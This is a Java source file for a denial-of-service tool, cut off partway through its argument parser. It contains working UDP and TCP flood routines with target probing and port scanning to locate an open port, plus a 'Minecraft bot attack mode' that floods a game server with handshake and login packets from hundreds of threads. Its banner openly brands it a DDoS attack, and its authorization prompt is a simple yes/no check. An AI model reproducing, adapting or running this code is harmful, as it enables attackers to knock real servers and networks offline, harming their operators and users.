import java.io.*;
import java.net.*;
import java.nio.ByteBuffer;
import java.nio.channels.ClosedByInterruptException;
import java.nio.channels.DatagramChannel;
import java.util.*;
import java.util.concurrent.*;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicLong;
import java.util.concurrent.atomic.LongAdder;


class DDOSAttack {

    // ==================== Constants ====================
    static final int IP_HEADER_LEN = 20;
    static final int UDP_HEADER_LEN = 8;
    static final int TCP_HEADER_LEN = 20;
    static final int MIN_PAYLOAD = 64;
    static final int MAX_PAYLOAD = 65000;
    static final int TCP_DEFAULT_PAYLOAD = 64;
    static final int UDP_DEFAULT_PAYLOAD = 1490;
    static final long RATE_LIMITER_MAX_WAIT_MS = 100L;
    static final int TCP_PROBE_TIMEOUT_MS = 1000;
    static final int UDP_PROBE_TIMEOUT_MS = 500;
    static final int SCAN_PORT_TIMEOUT_MS = 300;

    static final int[] QUICK_SCAN_PORTS = {
        80, 443, 22, 8080, 8443, 53, 21, 25, 110, 143,
        993, 995, 3306, 5432, 3389, 5900
    };

    // ==================== Config ====================
    static class Config {
        String targetIP;
        int targetPort;
        double gb;
        int packetSize = -1;
        int numThreads = 4;
        int burstSize = 50;
        double rateLimit = 0.0;
        int duration = 0;
        int srcPortBase = -1;
        boolean randomTargetPort = false;
        boolean bindLocal = false;
        boolean varyPayload = true;
        boolean useTcp = false;
        String logFile = null;
        int maxRetries = 3;
        boolean assumeYes = false;
        boolean noCheck = false;
        boolean strictCheck = false;

        long totalPackets;
        int payloadSize;
        int overhead;
        int totalWireBytes;
    }

    // ==================== Stats ====================
    static class Stats {
        final LongAdder sent = new LongAdder();
        final LongAdder bytesSent = new LongAdder();
        final LongAdder dropped = new LongAdder();
        final AtomicLong attempts = new AtomicLong(0);

        final LongAdder errBind = new LongAdder();
        final LongAdder errPortUnreach = new LongAdder();
        final LongAdder errIO = new LongAdder();
        final LongAdder errOther = new LongAdder();

        static final int ERR_HISTORY_MAX = 10;
        private final ArrayDeque<String> recentErrors = new ArrayDeque<>();
        private int recentErrorsSize = 0;
        private final Object recentErrorsLock = new Object();

        final ErrorRateLimiter errorLimiter = new ErrorRateLimiter(5);

        boolean reserveAttempt(long limit) {
            while (true) {
                long cur = attempts.get();
                if (cur >= limit) return false;
                if (attempts.compareAndSet(cur, cur + 1)) return true;
            }
        }

        void recordError(String category, String tag, String detail) {
            switch (category) {
                case "bind": errBind.increment(); break;
                case "port_unreach": errPortUnreach.increment(); break;
                case "io": errIO.increment(); break;
                default: errOther.increment(); break;
            }
            if (errorLimiter.allow()) {
                synchronized (recentErrorsLock) {
                    recentErrors.addLast("[" + tag + "] " + category + ": " + detail);
                    recentErrorsSize++;
                    while (recentErrorsSize > ERR_HISTORY_MAX) {
                        recentErrors.pollFirst();
                        recentErrorsSize--;
                    }
                }
            }
        }

        List<String> snapshotErrors() {
            synchronized (recentErrorsLock) {
                return new ArrayList<>(recentErrors);
            }
        }

        long totalErrors() {
            return errBind.longValue() + errPortUnreach.longValue()
                 + errIO.longValue() + errOther.longValue();
        }
    }

    // ==================== Error Rate Limiter ====================
    static class ErrorRateLimiter {
        final int maxPerSec;
        long windowStart;
        int count;
        long suppressed;

        ErrorRateLimiter(int maxPerSec) {
            this.maxPerSec = maxPerSec;
            this.windowStart = System.currentTimeMillis();
        }

        synchronized boolean allow() {
            long now = System.currentTimeMillis();
            if (now - windowStart > 1000) {
                windowStart = now;
                count = 0;
            }
            if (count < maxPerSec) {
                count++;
                return true;
            }
            suppressed++;
            return false;
        }

        synchronized long suppressed() { return suppressed; }
    }

    // ==================== Global Rate Limiter ====================
    static class GlobalRateLimiter {
        final double tokensPerSecond;
        final double maxTokens;
        double tokens;
        long lastRefillNs;
        final Object lock = new Object();

        GlobalRateLimiter(double secondsPerBurst, int burstSize) {
            if (secondsPerBurst > 0 && burstSize > 0) {
                double tps = burstSize / secondsPerBurst;
                if (tps < 0.001) {
                    System.err.println("[!] rateLimit too large, tokensPerSecond floored to 0.001");
                    tps = 0.001;
                }
                this.tokensPerSecond = tps;
                this.maxTokens = Math.max(1.0, burstSize * 2.0);
            } else {
                this.tokensPerSecond = 0;
                this.maxTokens = 0;
            }
            this.tokens = maxTokens;
            this.lastRefillNs = System.nanoTime();
        }

        void acquire(int n) throws InterruptedException {
            if (tokensPerSecond <= 0) return;
            if (n <= 0) return;
            while (true) {
                synchronized (lock) {
                    refill();
                    if (tokens >= n) {
                        tokens -= n;
                        return;
                    }
                    double needed = n - tokens;
                    double neededMs = needed / tokensPerSecond * 1000.0;
                    long waitMs;
                    if (neededMs > RATE_LIMITER_MAX_WAIT_MS) {
                        waitMs = RATE_LIMITER_MAX_WAIT_MS;
                    } else if (neededMs < 1.0) {
                        waitMs = 1;
                    } else {
                        waitMs = (long) neededMs;
                    }
                    try {
                        lock.wait(waitMs);
                    } catch (InterruptedException e) {
                        Thread.currentThread().interrupt();
                        throw e;
                    }
                }
            }
        }

        private void refill() {
            long now = System.nanoTime();
            double elapsed = (now - lastRefillNs) / 1e9;
            if (elapsed > 0) {
                tokens = Math.min(maxTokens, tokens + elapsed * tokensPerSecond);
                lastRefillNs = now;
            }
        }
    }

    // ==================== Logger ====================
    static class Logger {
        final PrintWriter fp;
        final Object lock = new Object();

        Logger(String path) {
            PrintWriter w = null;
            if (path != null) {
                try {
                    w = new PrintWriter(new FileWriter(path, true));
                } catch (IOException e) {
                    System.err.println("[!] Cannot open log file: " + e.getMessage());
                }
            }
            this.fp = w;
        }

        void log(String msg) {
            synchronized (lock) {
                System.out.println(msg);
                if (fp != null) { fp.println(msg); fp.flush(); }
            }
        }

        void err(String msg) {
            synchronized (lock) {
                System.err.println(msg);
                if (fp != null) { fp.println(msg); fp.flush(); }
            }
        }

        void close() {
            synchronized (lock) {
                if (fp != null) fp.close();
            }
        }
    }

    // ==================== Probe Result ====================
    static class ProbeResult {
        boolean tcpReachable = false;
        boolean tcpRefused = false;
        Boolean udpReachable = null;
        String tcpDetail = "";
        String udpDetail = "";

        boolean definitelyInvalid() {
            if (Boolean.FALSE.equals(udpReachable)) return true;
            if (tcpRefused && udpReachable == null) return true;
            return false;
        }

        boolean likelyReachable() {
            return tcpReachable || Boolean.TRUE.equals(udpReachable);
        }
    }

    // ==================== Port Probing ====================
    static ProbeResult probeTarget(String ip, int port, boolean tcpMode, Logger logger) {
        ProbeResult r = new ProbeResult();

        try (Socket s = new Socket()) {
            s.connect(new InetSocketAddress(ip, port), TCP_PROBE_TIMEOUT_MS);
            r.tcpReachable = true;
            r.tcpDetail = "TCP connection succeeded";
        } catch (SocketTimeoutException e) {
            r.tcpDetail = "TCP timeout (" + TCP_PROBE_TIMEOUT_MS + "ms)";
        } catch (ConnectException e) {
            r.tcpRefused = true;
            r.tcpDetail = "TCP refused: " + (e.getMessage() != null ? e.getMessage() : "connection refused");
        } catch (Exception e) {
            r.tcpDetail = "TCP error: " + e.getClass().getSimpleName()
                    + " (" + e.getMessage() + ")";
        }

        if (tcpMode) {
            if (r.tcpRefused) {
                r.udpReachable = Boolean.FALSE;
                r.udpDetail = "Skipped (TCP mode, TCP refused)";
            }
            return r;
        }

        if (r.tcpReachable) {
            r.udpDetail = "Skipped (TCP already reachable)";
            return r;
        }

        try (DatagramSocket ds = new DatagramSocket()) {
            ds.setSoTimeout(UDP_PROBE_TIMEOUT_MS);
            ds.connect(InetAddress.getByName(ip), port);
            ds.send(new DatagramPacket(new byte[1], 1));

            byte[] buf = new byte[1024];
            DatagramPacket resp = new DatagramPacket(buf, buf.length);
            try {
                ds.receive(resp);
                r.udpReachable = Boolean.TRUE;
                r.udpDetail = "UDP received " + resp.getLength() + " byte response";
            } catch (SocketTimeoutException te) {
                r.udpReachable = null;
                r.udpDetail = "UDP no response (may be open but silent, or filtered)";
            } catch (SocketException se) {
                r.udpReachable = Boolean.FALSE;
                String m = se.getMessage();
                r.udpDetail = "UDP ICMP unreachable: " + (m != null ? m : "no message (Windows ICMP)");
            }
        } catch (UnknownHostException e) {
            r.udpDetail = "UDP unknown host: " + e.getMessage();
        } catch (SocketException e) {
            r.udpDetail = "UDP socket init failed: " + e.getMessage();
        } catch (IOException e) {
            r.udpDetail = "UDP IO error: " + e.getMessage();
        }

        return r;
    }

    static void printProbeResult(ProbeResult r, Logger logger) {
        logger.log("    TCP: " + (r.tcpReachable ? "open" : (r.tcpRefused ? "refused" : "unreachable"))
                + " (" + r.tcpDetail + ")");
        if (r.udpDetail != null && !r.udpDetail.isEmpty()) {
            String udpState;
            if (Boolean.TRUE.equals(r.udpReachable)) udpState = "open";
            else if (Boolean.FALSE.equals(r.udpReachable)) udpState = "closed (ICMP)";
            else udpState = "unknown (timeout)";
            logger.log("    UDP: " + udpState + " (" + r.udpDetail + ")");
        }
    }

    // ==================== Port Scanning ====================
    static boolean checkTcpPort(String ip, int port) {
        try (Socket s = new Socket()) {
            s.connect(new InetSocketAddress(ip, port), SCAN_PORT_TIMEOUT_MS);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    static int scanPorts(String ip, int[] ports, Logger logger) {
        int total = ports.length;
        long startTime = System.currentTimeMillis();
        boolean verbose = total <= 64;

        for (int i = 0; i < total; i++) {
            if (Thread.currentThread().isInterrupted()) {
                logger.log("[!] Scan interrupted");
                return -1;
            }
            int p = ports[i];

            if (verbose || i % 500 == 0 || i == total - 1) {
                logger.log("[>] Probing port: " + p + " (" + (i + 1) + "/" + total + ")");
            }

            if (checkTcpPort(ip, p)) {
                logger.log("[+] Found open port: " + p);
                return p;
            }
        }
        long elapsed = System.currentTimeMillis() - startTime;
        logger.log("[!] Scan complete, no open ports found (took " + (elapsed / 1000.0) + " s)");
        return -1;
    }

    static int promptAndScan(String ip, Logger logger, BufferedReader reader) {
        while (true) {
            logger.log("");
            logger.log("[?] Select scan mode:");
            logger.log("[*] 1. Quick scan (common ports)");
            logger.log("[*] 2. Full port scan (1-65535, slow)");
            logger.log("[*] 3. Custom range");

            System.out.print("[?] Enter option (1/2/3): ");
            System.out.flush();
            String line;
            try {
                line = reader.readLine();
            } catch (IOException e) {
                return -1;
            }
            if (line == null) return -1;
            line = line.trim();

            int[] ports = null;
            if ("1".equals(line)) {
                ports = QUICK_SCAN_PORTS;
                logger.log("[>] Scan range: quick scan (" + QUICK_SCAN_PORTS.length + " common ports)");
            } else if ("2".equals(line)) {
                ports = new int[65535];
                for (int i = 0; i < 65535; i++) ports[i] = i + 1;
                logger.log("[>] Scan range: full ports 1-65535 (may take hours)");
            } else if ("3".equals(line)) {
                try {
                    System.out.print("[?] Start port: ");
                    System.out.flush();
                    String s = reader.readLine();
                    if (s == null) return -1;
                    int start = Integer.parseInt(s.trim());

                    System.out.print("[?] End port: ");
                    System.out.flush();
                    String e = reader.readLine();
                    if (e == null) return -1;
                    int end = Integer.parseInt(e.trim());

                    if (start < 1 || end > 65535 || start > end) {
                        logger.log("[!] Invalid port range, please retry");
                        continue;
                    }
                    ports = new int[end - start + 1];
                    for (int i = 0; i < ports.length; i++) ports[i] = start + i;
                    logger.log("[>] Scan range: " + start + "-" + end + " (" + ports.length + " ports)");
                } catch (NumberFormatException ex) {
                    logger.log("[!] Invalid input, please retry");
                    continue;
                } catch (IOException ex) {
                    return -1;
                }
            } else {
                logger.log("[!] Please enter 1, 2 or 3");
                continue;
            }

            logger.log("[>] Scanning ports " + ports[0] + "-" + ports[ports.length - 1] + ", please wait...");
            return scanPorts(ip, ports, logger);
        }
    }

    static int interactiveResolvePort(String ip, int originalPort,
                                       Logger logger, BufferedReader reader) {
        logger.log("[!] Target port " + originalPort + " is likely closed or unreachable.");
        logger.log("    (TCP refused, or UDP ICMP unreachable)");

        while (true) {
            System.out.print("[?] Start port scan to find an available port? (y/n): ");
            System.out.flush();
            String choice;
            try {
                choice = reader.readLine();
            } catch (IOException e) {
                return -1;
            }
            if (choice == null) return -1;
            choice = choice.trim().toLowerCase();

            if ("y".equals(choice) || "yes".equals(choice)) {
                int found = promptAndScan(ip, logger, reader);
                if (found > 0) {
                    logger.log("[+] Will use discovered port: " + found);
                    return found;
                }
                while (true) {
                    System.out.print("[?] Use original port " + originalPort + " and force send? (y/n): ");
                    System.out.flush();
                    String force;
                    try {
                        force = reader.readLine();
                    } catch (IOException e) {
                        return -1;
                    }
                    if (force == null) return -1;
                    force = force.trim().toLowerCase();
                    if ("y".equals(force) || "yes".equals(force)) {
                        logger.log("[*] Will use original port " + originalPort + " and force send");
                        return originalPort;
                    } else if ("n".equals(force) || "no".equals(force)) {
                        logger.log("[>] User cancelled");
                        return -1;
                    } else {
                        logger.log("[!] Please enter y or n");
                    }
                }
            } else if ("n".equals(choice) || "no".equals(choice)) {
                while (true) {
                    System.out.print("[?] Use original port " + originalPort + " and force send? (y/n): ");
                    System.out.flush();
                    String force;
                    try {
                        force = reader.readLine();
                    } catch (IOException e) {
                        return -1;
                    }
                    if (force == null) return -1;
                    force = force.trim().toLowerCase();
                    if ("y".equals(force) || "yes".equals(force)) {
                        logger.log("[*] Will use original port " + originalPort + " and force send");
                        return originalPort;
                    } else if ("n".equals(force) || "no".equals(force)) {
                        logger.log("[>] User cancelled");
                        return -1;
                    } else {
                        logger.log("[!] Please enter y or n");
                    }
                }
            } else {
                logger.log("[!] Please enter y or n");
            }
        }
    }

    // ==================== Main (dispatch) ====================
    public static void main(String[] args) throws Exception {
        // 1. Detect --minecraft / --mc
        for (String a : args) {
            if ("--minecraft".equals(a) || "--mc".equals(a)) {
                runMinecraftMode();
                return;
            }
        }

        // 2. Detect -h / --help
        for (String a : args) {
            if ("-h".equals(a) || "--help".equals(a)) {
                printUsage();
                return;
            }
        }

        // 3. Try silent arg parse (no error printing)
        Config cfg = new Config();
        boolean ok;
        PrintStream origErr = System.err;
        try {
            System.setErr(new PrintStream(new ByteArrayOutputStream()));
            ok = parseArgs(args, cfg);
        } finally {
            System.setErr(origErr);
        }

        // 4. Args incomplete/invalid -> launch Minecraft GUI mode
        if (!ok) {
            runMinecraftMode();
            return;
        }

        // 5. Args complete -> run UDP/TCP flood
        finalizeConfig(cfg);
        if (cfg.totalPackets <= 0) {
            System.err.println("[!] Traffic too small after finalization");
            System.exit(1);
        }

        Logger logger = new Logger(cfg.logFile);

        List<InetAddress> localAddresses = new ArrayList<>();
        if (cfg.bindLocal) {
            localAddresses = enumerateLocalAddresses();
            if (localAddresses.isEmpty()) {
                logger.err("[!] No local addresses available, --bind-local disabled");
                cfg.bindLocal = false;
            }
        }

        InetSocketAddress[] portAddresses = null;
        if (cfg.randomTargetPort && !cfg.useTcp) {
            portAddresses = new InetSocketAddress[65536];
            for (int i = 1; i <= 65535; i++) {
                portAddresses[i] = new InetSocketAddress(cfg.targetIP, i);
            }
        }

        Stats stats = new Stats();
        GlobalRateLimiter limiter = new GlobalRateLimiter(cfg.rateLimit, cfg.burstSize);

        printSummary(cfg, logger);

        if (cfg.noCheck) {
            logger.log("[*] Skipped port probe (--no-check)");
        } else {
            logger.log("[*] Probing target " + cfg.targetIP + ":" + cfg.targetPort + " ...");
            ProbeResult probe = probeTarget(cfg.targetIP, cfg.targetPort, cfg.useTcp, logger);
            printProbeResult(probe, logger);

            if (probe.definitelyInvalid()) {
                if (cfg.strictCheck) {
                    logger.err("[!] --strict-check: target port confirmed unreachable, exiting.");
                    logger.err("    Use --no-check to skip probing and force attack.");
                    logger.close();
                    System.exit(1);
                }
                if (System.console() == null) {
                    logger.err("[!] Target port confirmed unreachable, and no TTY for interactive scan.");
                    logger.err("    - Add --no-check to skip probing and force attack");
                    logger.err("    - Or add --strict-check to explicitly exit when probe fails");
                    logger.close();
                    System.exit(1);
                }
                BufferedReader reader = new BufferedReader(new InputStreamReader(System.in));
                int resolved = interactiveResolvePort(
                        cfg.targetIP, cfg.targetPort, logger, reader);
                if (resolved < 0) {
                    logger.close();
                    return;
                }
                cfg.targetPort = resolved;
                logger.log("[+] Final target port: " + cfg.targetPort);
            } else if (!probe.likelyReachable()) {
                logger.log("[!] Warning: target did not respond to TCP/UDP probe (ICMP may be filtered by firewall).");
                logger.log("    Continuing...");
            } else {
                logger.log("[+] Target reachable.");
            }
        }

        if (!confirmAttack(cfg, logger)) {
            logger.log("[>] User cancelled");
            logger.close();
            return;
        }

        long startTime = System.currentTimeMillis();
        if (cfg.useTcp) {
            runTcpAttack(cfg, stats, limiter, localAddresses, logger);
        } else {
            runUdpAttack(cfg, stats, limiter, portAddresses, localAddresses, logger);
        }
        long elapsed = System.currentTimeMillis() - startTime;

        printFinalStats(cfg, stats, elapsed, logger);
        logger.close();
    }

    // ====================================================================
    // ==================== Minecraft Bot Attack Mode ====================
    // ====================================================================

    static final int MC_PROTOCOL_VERSION = 757;   // 1.18.1
    static final int MC_DEFAULT_PORT = 25565;

    static class MCAddr {
        String host;
        String ip;
        int port;
    }

    static class MinecraftStats {
        final LongAdder success = new LongAdder();
        final LongAdder failed = new LongAdder();
        final LongAdder bytes = new LongAdder();
        final AtomicLong counter = new AtomicLong(0);
    }

    static BufferedReader mcReader = new BufferedReader(new InputStreamReader(System.in));

    static void clearScreen() {
        try {
            if (System.getProperty("os.name").toLowerCase().contains("win")) {
                new ProcessBuilder("cmd", "/c", "cls").inheritIO().start().waitFor();
            } else {
                new ProcessBuilder("clear").inheritIO().start().waitFor();
            }
        } catch (Exception ignored) {}
    }

    // Calls figlet, returns true on success
    static boolean runFiglet(String text) {
        try {
            Process p = new ProcessBuilder("figlet", text).start();
            try (BufferedReader r = new BufferedReader(
                    new InputStreamReader(p.getInputStream()))) {
                String line;
                while ((line = r.readLine()) != null) {
                    System.out.println(line);
                }
            }
            return p.waitFor() == 0;
        } catch (Exception e) {
            return false;
        }
    }

    // ==================== GUI banner  ====================
    // Returns true = continue, false = cancel or EOF
    static boolean showMinecraftBanner() {
        // ---------- 1. MMM banner + severe warning ----------
        clearScreen();
        System.out.println("MMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMM   Sucodesu");
        System.out.println("M       MMM M       MMM MMM     MMM MM       MM   Sucodesu");
        System.out.println("M  MMMM   M M  MMMM   M M   MMM   M M  MMMMM  M   Sucodesu");
        System.out.println("M  MMMMM  M M  MMMMM  M M  MMMMM  M M        MM   Sucodesu");
        System.out.println("M  MMMMM  M M  MMMMM  M M  MMMMM  M MMMMMMM   M   Sucodesu");
        System.out.println("M  MMMM   M M  MMMM   M M   MMM   M M   MMM   M   Sucodesu");
        System.out.println("M        MM M        MM MMM     MMM MM       MM   Sucodesu");
        System.out.println("MMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMM   Sucodesu");
        System.out.println("========================= SEVERE WARNING ==================");
        System.out.println("You have crossed the legal and moral boundaries. ");
        System.out.println("===========================================================");

        // ---------- 2. [Y/N] confirmation ----------
        while (true) {
            System.out.print("[?] Continue? [Y/N]: ");
            System.out.flush();
            String line;
            try {
                line = mcReader.readLine();
            } catch (IOException e) {
                return false;
            }
            if (line == null) return false;
            line = line.trim().toLowerCase();
            if (line.equals("y") || line.equals("yes")) {
                break;
            } else if (line.equals("n") || line.equals("no")) {
                System.out.println("[>] User cancelled.");
                return false;
            } else {
                System.out.println("[!] Please enter Y or N.");
            }
        }

        // ---------- 3. Clear screen, try Figlet (use Figlet if available, else ASCII fallback) ----------
        clearScreen();
        if (!runFiglet("DDOS-Attack")) {
            System.out.println(" ____  ____   ___  ____          _   _   _             _     ");
            System.out.println("|  _ \\|  _ \\ / _ \\/ ___|        / \\ | |_| |_ __ _  ___| | __ ");
            System.out.println("| | | | | | | | | \\___ \\ _____ / _ \\| __| __/ _` |/ __| |/ / ");
            System.out.println("| |_| | |_| | |_| |___) |_____/ ___ \\ |_| || (_| | (__|   <  ");
            System.out.println("|____/|____/ \\___/|____/     /_/   \\_\\__|\\__\\__,_|\\___|_|\\_\\ ");
        }

        // ---------- 4. Separator + Author/GitHub  ----------
        System.out.println("==================================================================");
        System.out.println("Author  : Su-StackTrace");
        System.out.println("GitHub  : https://github.com/BC-809/DDoS-Attack_t3g85hxb670.git");
        System.out.println("==================================================================");
        System.out.println("");

        return true;
    }

    static String mcPrompt(String prompt) throws IOException {
        System.out.print(prompt);
        System.out.flush();
        String line = mcReader.readLine();
        if (line == null) throw new IOException("EOF");
        return line;
    }

    static int mcPromptInt(String prompt, int min, int max) throws IOException {
        while (true) {
            String s = mcPrompt(prompt);
            s = s.trim();
            try {
                int v = Integer.parseInt(s);
                if (v < min || v > max) {
                    System.out.println("[!] Value must be between " + min + " and " + max + ".");
                    continue;
                }
                return v;
            } catch (NumberFormatException e) {
                System.out.println("[!] Please enter a valid integer.");
            }
        }
    }

    static double mcPromptDouble(String prompt, double min, Double defVal) throws IOException {
        while (true) {
            String s = mcPrompt(prompt);
            s = s.trim();
            if (s.isEmpty() && defVal != null) return defVal;
            try {
                double v = Double.parseDouble(s);
                if (v <= min) {
                    System.out.println("[!] Value must be greater than " + min + ".");
                    continue;
                }
                return v;
            } catch (NumberFormatException e) {
                System.out.println("[!] Please enter a valid number.");
            }
        }
    }

    static MCAddr parseMCAddr(String addrStr) throws Exception {
        String host;
        int port = MC_DEFAULT_PORT;

        if (addrStr.contains(":")) {
            int idx = addrStr.lastIndexOf(':');
            host = addrStr.substring(0, idx);
            try {
                port = Integer.parseInt(addrStr.substring(idx + 1));
            } catch (NumberFormatException e) {
                throw new Exception("Invalid port format, use host:port format.");
            }
        } else {
            host = addrStr;
        }

        if (port < 1 || port > 65535) {
            throw new Exception("Port must be between 1-65535.");
        }

        InetAddress addr;
        try {
            addr = InetAddress.getByName(host);
        } catch (UnknownHostException e) {
            throw new Exception("DNS resolution failed: " + e.getMessage());
        }

        MCAddr mc = new MCAddr();
        mc.host = host;
        mc.ip = addr.getHostAddress();
        mc.port = port;
        return mc;
    }

    static String nextBotName(MinecraftStats stats) {
        return "Player_" + stats.counter.incrementAndGet();
    }

    static byte[] encodeVarint(int value) {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        while (true) {
            int temp = value & 0x7F;
            value >>>= 7;
            if (value != 0) temp |= 0x80;
            out.write(temp);
            if (value == 0) break;
        }
        return out.toByteArray();
    }

    // Helper: write byte[] to ByteArrayOutputStream without checked IOException
    static void writeBytes(ByteArrayOutputStream out, byte[] data) {
        out.write(data, 0, data.length);
    }

    static byte[] encodeString(String s) {
        try {
            byte[] data = s.getBytes("UTF-8");
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            writeBytes(out, encodeVarint(data.length));
            writeBytes(out, data);
            return out.toByteArray();
        } catch (UnsupportedEncodingException e) {
            throw new RuntimeException(e);
        }
    }

    static byte[] packMCFrame(byte[] packetData) {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        writeBytes(out, encodeVarint(packetData.length));
        writeBytes(out, packetData);
        return out.toByteArray();
    }

    static byte[] createHandshakePacket(String host, int port, int nextState) {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        out.write(0x00);
        writeBytes(out, encodeVarint(MC_PROTOCOL_VERSION));
        writeBytes(out, encodeString(host));
        out.write((port >> 8) & 0xFF);
        out.write(port & 0xFF);
        writeBytes(out, encodeVarint(nextState));
        return packMCFrame(out.toByteArray());
    }

    static byte[] createLoginStartPacket(String username) {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        out.write(0x00);
        writeBytes(out, encodeString(username));
        return packMCFrame(out.toByteArray());
    }

    static void mcAttackThread(String host, int port, String ip, double rate,
                                MinecraftStats stats, AtomicBoolean stop) {
        while (!stop.get()) {
            Socket sock = null;
            try {
                sock = new Socket();
                sock.connect(new InetSocketAddress(ip, port), 5000);

                String username = nextBotName(stats);
                byte[] handshake = createHandshakePacket(host, port, 2);
                byte[] loginStart = createLoginStartPacket(username);

                byte[] payload = new byte[handshake.length + loginStart.length];
                System.arraycopy(handshake, 0, payload, 0, handshake.length);
                System.arraycopy(loginStart, 0, payload, handshake.length, loginStart.length);

                OutputStream os = sock.getOutputStream();
                os.write(payload);
                os.flush();

                stats.success.increment();
                stats.bytes.add(payload.length);

                Thread.sleep(100);
            } catch (Exception e) {
                stats.failed.increment();
            } finally {
                if (sock != null) {
                    try { sock.close(); } catch (Exception ignored) {}
                }
                try {
                    long delayMs = (long)(1000.0 / (rate > 0 ? rate : 0.1));
                    if (delayMs < 1) delayMs = 1;
                    Thread.sleep(delayMs);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    break;
                }
            }
        }
    }

    static void runMinecraftMode() throws Exception {
        if (!showMinecraftBanner()) {
            return;
        }

        MCAddr target = null;
        while (target == null) {
            String addrStr = mcPrompt("[?] Target server address (e.g. play.example.com:25565): ");
            addrStr = addrStr.trim();
            if (addrStr.isEmpty()) {
                System.out.println("[!] Address cannot be empty.");
                continue;
            }
            try {
                target = parseMCAddr(addrStr);
                System.out.println("[>] Resolved: " + target.host + " -> "
                        + target.ip + ":" + target.port);
            } catch (Exception e) {
                System.out.println("[!] " + e.getMessage());
            }
        }

        int threadsCount = mcPromptInt("[?] Attack thread count (recommended 100-500): ", 1, 10000);
        double duration = mcPromptDouble("[?] Attack duration (seconds): ", 0, null);
        double connRate = mcPromptDouble(
                "[?] Connections per thread per second (default 10.0): ", 0, 10.0);

        System.out.println();
        System.out.println("[*] Target: " + target.host + " ("
                + target.ip + ":" + target.port + ")");
        System.out.println("[*] Threads: " + threadsCount);
        System.out.println("[*] Duration: " + duration + " seconds");
        System.out.println("[*] Connections per thread per second: " + connRate);

        System.out.println();
        System.out.println("[!] Final warning: you are about to launch a bot attack on the target Minecraft server.");
        while (true) {
            String confirm = mcPrompt(
                    "[?] Confirm this is a server you are legally authorized to test (yes/no): ");
            confirm = confirm.trim().toLowerCase();
            if (confirm.equals("yes")) break;
            if (confirm.equals("no")) {
                System.out.println("[>] User cancelled.");
                return;
            }
            System.out.println("[!] Please enter yes or no.");
        }

        System.out.println();
        System.out.println("[>] Launching " + threadsCount + " attack threads...");

        final MinecraftStats mcStats = new MinecraftStats();
        final AtomicBoolean stop = new AtomicBoolean(false);

        Runtime.getRuntime().addShutdownHook(new Thread(() -> {
            stop.set(true);
            System.out.println("\n[!] Interrupt signal received.");
        }));

        // Capture target fields into effectively-final locals for lambda use
        final String targetHost = target.host;
        final String targetIp = target.ip;
        final int targetPort = target.port;

        Thread[] workers = new Thread[threadsCount];
        for (int i = 0; i < threadsCount; i++) {
            workers[i] = new Thread(() ->
                    mcAttackThread(targetHost, targetPort, targetIp,
                            connRate, mcStats, stop));
            workers[i].setDaemon(true);
            workers[i].start();
        }

        System.out.println("[>] Attack started, duration " + duration
                + " seconds. Press Ctrl+C to stop early...");

        long startTime = System.currentTimeMillis();
        long endTime = startTime + (long)(duration * 1000);
        long nextReportTime = startTime + 5000;

        try {
            while (!stop.get()) {
                long now = System.currentTimeMillis();
                if (now >= endTime) break;

                if (now >= nextReportTime) {
                    long elapsed = (now - startTime) / 1000;
                    long s = mcStats.success.sum();
                    long f = mcStats.failed.sum();
                    long b = mcStats.bytes.sum();
                    System.out.printf("[>] Elapsed %ds | Success: %d | Failed: %d | Data: %.1f KB%n",
                            elapsed, s, f, b / 1024.0);
                    nextReportTime = now + 5000;
                }
                Thread.sleep(100);
            }
        } catch (InterruptedException ignored) {}

        stop.set(true);
        System.out.println("[>] Waiting for all threads to exit...");
        for (Thread t : workers) {
            try { t.join(2000); } catch (InterruptedException ignored) {}
        }

        long elapsed = System.currentTimeMillis() - startTime;
        long s = mcStats.success.sum();
        long f = mcStats.failed.sum();
        long b = mcStats.bytes.sum();
        System.out.println();
        System.out.printf("[>] Attack finished. Total connection attempts: %d | Success: %d | Failed: %d | "
                        + "Data: %.1f KB | Elapsed: %.2fs%n",
                s + f, s, f, b / 1024.0, elapsed / 1000.0);
    }

    // ====================================================================
    // ==================== Original UDP/TCP Mode Code ====================
    // ====================================================================

    static final Set<String> NEGATIVE_VALUE_OPTIONS = new HashSet<>(Arrays.asList(
            "-s", "--src-port"
    ));

    static boolean parseArgs(String[] args, Config cfg) {
        Map<String, String> params = new HashMap<>();
        for (int i = 0; i < args.length; i++) {
            String arg = args[i];
            if (!arg.startsWith("-")) {
                System.err.println("[!] Unexpected argument: " + arg);
                return false;
            }
            if (arg.startsWith("--") && arg.contains("=")) {
                int eq = arg.indexOf('=');
                params.put(arg.substring(0, eq), arg.substring(eq + 1));
                continue;
            }
            boolean isLong = arg.startsWith("--");
            boolean takesValue = isLong || NEGATIVE_VALUE_OPTIONS.contains(arg)
                    || isKnownValueOption(arg);
            if (takesValue && i + 1 < args.length && isValue(args[i + 1], arg)) {
                params.put(arg, args[i + 1]);
                i++;
            } else if (isLong) {
                System.err.println("[!] " + arg + " missing argument value");
                return false;
            } else {
                params.put(arg, "true");
            }
        }

        if (params.containsKey("-h") || params.containsKey("--help")) {
            printUsage();
            return false;
        }

        cfg.targetIP = params.getOrDefault("-t", params.get("--target"));
        if (cfg.targetIP == null) {
            System.err.println("[!] Missing -t/--target");
            return false;
        }
        try {
            InetAddress.getByName(cfg.targetIP);
        } catch (UnknownHostException e) {
            System.err.println("[!] Invalid target IP: " + cfg.targetIP);
            return false;
        }

        String portStr = params.getOrDefault("-p", params.get("--port"));
        if (portStr == null) {
            System.err.println("[!] Missing -p/--port");
            return false;
        }
        try {
            cfg.targetPort = Integer.parseInt(portStr);
        } catch (NumberFormatException e) {
            System.err.println("[!] Invalid port: " + portStr);
            return false;
        }
        if (cfg.targetPort < 1 || cfg.targetPort > 65535) {
            System.err.println("[!] Port out of range: " + cfg.targetPort);
            return false;
        }

        String gbStr = params.getOrDefault("-g", params.get("--gb"));
        if (gbStr == null) {
            System.err.println("[!] Missing -g/--gb");
            return false;
        }
        try {
            cfg.gb = Double.parseDouble(gbStr);
